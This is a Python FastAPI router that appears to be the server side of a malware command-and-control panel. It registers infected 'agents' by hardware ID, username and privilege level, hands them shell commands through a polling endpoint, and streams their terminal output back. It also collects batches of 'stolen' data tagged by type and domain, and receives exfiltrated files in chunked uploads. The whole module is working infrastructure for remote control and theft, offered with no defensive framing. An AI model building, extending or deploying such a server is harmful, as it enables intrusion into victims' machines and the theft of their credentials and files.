from __future__ import annotations

import base64
import binascii
import uuid
from datetime import UTC, datetime

from fastapi import APIRouter, HTTPException, Request, status
from pydantic import BaseModel
from sqlalchemy import select, update
from sqlalchemy.dialects.postgresql import insert as pg_insert

from app.core.deps import CurrentAgent, DbSession
from app.core.hub import hub
from app.core.security import create_agent_token, hash_token
from app.db.models import Agent, AgentStatus, StolenData, StolenType, Task, TaskStatus
from app.schemas.agent import AgentRegister, AgentRegistered, Heartbeat
from app.schemas.stolen import StolenBatch
from app.schemas.task import TaskResult
from app.schemas.upload import UploadChunk, UploadFinish, UploadInit, UploadInitOut
from app.services import storage

router = APIRouter()


def _client_ip(request: Request) -> str:
    fwd = request.headers.get("x-forwarded-for")
    if fwd:
        return fwd.split(",")[0].strip()
    return request.client.host if request.client else ""


@router.post("/register", response_model=AgentRegistered, status_code=status.HTTP_201_CREATED)
async def register(payload: AgentRegister, request: Request, session: DbSession) -> AgentRegistered:
    ip = _client_ip(request)
    agent = await session.scalar(select(Agent).where(Agent.hwid == payload.hwid))
    now = datetime.now(UTC)

    if agent is None:
        agent = Agent(
            hwid=payload.hwid,
            token_hash="pending",
            hostname=payload.hostname,
            username=payload.username,
            os=payload.os,
            os_version=payload.os_version,
            arch=payload.arch,
            privileges=payload.privileges,
            agent_version=payload.agent_version,
            ip=ip,
            status=AgentStatus.OFFLINE,
            last_seen=now,
        )
        session.add(agent)
        await session.flush()
    else:
        agent.hostname = payload.hostname or agent.hostname
        agent.username = payload.username or agent.username
        agent.os = payload.os or agent.os
        agent.os_version = payload.os_version or agent.os_version
        agent.arch = payload.arch or agent.arch
        agent.privileges = payload.privileges or agent.privileges
        agent.agent_version = payload.agent_version or agent.agent_version
        agent.ip = ip
        agent.last_seen = now

    token = create_agent_token(agent.id, agent.hwid)
    agent.token_hash = hash_token(token)
    await session.flush()

    await hub.publish(
        "agent_registered",
        {"agent_id": str(agent.id), "hostname": agent.hostname, "ip": ip},
        agent_id=agent.id,
    )
    return AgentRegistered(agent_id=agent.id, token=token)


@router.post("/heartbeat", status_code=status.HTTP_204_NO_CONTENT)
async def heartbeat(payload: Heartbeat, request: Request, agent: CurrentAgent, session: DbSession) -> None:
    agent.last_seen = datetime.now(UTC)
    agent.ip = _client_ip(request) or agent.ip
    if agent.status != AgentStatus.ONLINE:
        agent.status = AgentStatus.ONLINE
    if payload.load is not None or payload.ram_free_mb is not None:
        await hub.publish(
            "agent_metrics",
            {"agent_id": str(agent.id), "load": payload.load, "ram_free_mb": payload.ram_free_mb},
            agent_id=agent.id,
        )


@router.get("/tasks/pending")
async def pending_tasks(agent: CurrentAgent, session: DbSession, limit: int = 20) -> dict:
    """Fallback-выдача задач, если SSE отвалился: агент забирает их поллингом."""
    rows = (
        await session.scalars(
            select(Task)
            .where(Task.agent_id == agent.id, Task.status == TaskStatus.PENDING)
            .order_by(Task.seq)
            .limit(min(limit, 100))
        )
    ).all()
    out = []
    for task in rows:
        task.status = TaskStatus.SENT
        task.sent_at = datetime.now(UTC)
        out.append({"id": str(task.id), "seq": task.seq, "command": task.command})
    return {"tasks": out}


# ---------- streaming terminal output ----------

class TaskOutput(BaseModel):
    task_id: uuid.UUID
    chunk: str


@router.post("/output", status_code=status.HTTP_204_NO_CONTENT)
async def task_output(payload: TaskOutput, agent: CurrentAgent, session: DbSession) -> None:
    task = await session.get(Task, payload.task_id)
    if task is None or task.agent_id != agent.id:
        return
    res = task.result or {}
    res["output"] = ((res.get("output") or "") + payload.chunk)[-262_144:]
    task.result = res
    task.status = TaskStatus.RUNNING
    await hub.publish(
        "task_output",
        {"task_id": str(task.id), "agent_id": str(agent.id), "chunk": payload.chunk},
        agent_id=agent.id,
    )


# ---------- results ----------

@router.post("/result", status_code=status.HTTP_204_NO_CONTENT)
async def submit_result(payload: TaskResult, agent: CurrentAgent, session: DbSession) -> None:
    task = await session.get(Task, payload.task_id)
    if task is None:
        raise HTTPException(status.HTTP_404_NOT_FOUND, "unknown task")
    if task.agent_id != agent.id:
        raise HTTPException(status.HTTP_403_FORBIDDEN, "task belongs to another agent")

    task.status = TaskStatus.DONE if payload.status == "done" else TaskStatus.ERROR
    task.result = payload.result
    task.error = payload.error
    task.exit_code = payload.exit_code
    task.duration_ms = payload.duration_ms
    task.finished_at = datetime.now(UTC)
    agent.last_seen = datetime.now(UTC)

    stolen_items = (payload.result or {}).get("stolen") or []
    stored = 0
    for item in stolen_items:
        try:
            stype = StolenType(item["type"])
        except (KeyError, ValueError):
            continue
        session.add(
            StolenData(
                agent_id=agent.id,
                type=stype,
                domain=item.get("domain"),
                data=item.get("data") or {},
            )
        )
        stored += 1

    await hub.publish(
        "task_result",
        {
            "task_id": str(task.id),
            "agent_id": str(agent.id),
            "status": task.status.value,
            "result": task.result,
            "error": task.error,
            "exit_code": task.exit_code,
            "duration_ms": task.duration_ms,
            "stolen_count": stored,
        },
        agent_id=agent.id,
    )
    if stored:
        await hub.publish("stolen_batch", {"agent_id": str(agent.id), "count": stored}, agent_id=agent.id)


@router.post("/stolen", status_code=status.HTTP_204_NO_CONTENT)
async def push_stolen(payload: StolenBatch, agent: CurrentAgent, session: DbSession) -> None:
    if not payload.items:
        return
    session.add_all(
        [
            StolenData(agent_id=agent.id, type=i.type, domain=i.domain, data=i.data)
            for i in payload.items
        ]
    )
    await hub.publish(
        "stolen_batch",
        {"agent_id": str(agent.id), "count": len(payload.items), "types": sorted({i.type.value for i in payload.items})},
        agent_id=agent.id,
    )


# ---------- chunked transfer ----------

@router.post("/upload/init", response_model=UploadInitOut, status_code=status.HTTP_201_CREATED)
async def upload_init(payload: UploadInit, agent: CurrentAgent, session: DbSession) -> UploadInitOut:
    record, chunk_size = await storage.init_upload(session, agent.id, payload)
    return UploadInitOut(upload_id=record.upload_id, chunk_size=chunk_size)


@router.post("/upload/chunk", status_code=status.HTTP_204_NO_CONTENT)
async def upload_chunk(payload: UploadChunk, agent: CurrentAgent, session: DbSession) -> None:
    try:
        raw = base64.b64decode(payload.data, validate=True)
    except (binascii.Error, ValueError):
        raise HTTPException(status.HTTP_400_BAD_REQUEST, "chunk is not valid base64") from None
    await storage.write_chunk(session, agent.id, payload.upload_id, payload.index, raw)


@router.post("/upload/finish")
async def upload_finish(payload: UploadFinish, agent: CurrentAgent, session: DbSession) -> dict:
    record = await storage.finalize_upload(session, agent.id, payload.upload_id, payload.sha256)
    await hub.publish(
        "file_ready",
        {"agent_id": str(agent.id), "file_id": str(record.id), "path": record.remote_path},
        agent_id=agent.id,
    )
    return {"file_id": str(record.id), "size": record.size, "sha256": record.sha256}


@router.get("/files/{file_id}")
async def download_file(file_id: uuid.UUID, agent: CurrentAgent, session: DbSession):
    record = await storage.get_file(session, agent.id, file_id)
    from fastapi.responses import FileResponse

    return FileResponse(record.local_path, filename=record.remote_path.rsplit("\\", 1)[-1])


@router.post("/unregister", status_code=status.HTTP_204_NO_CONTENT)
async def unregister(agent: CurrentAgent, session: DbSession) -> None:
    await session.execute(
        update(Agent).where(Agent.id == agent.id).values(status=AgentStatus.DEAD)
    )
    await hub.mark_offline(agent.id)
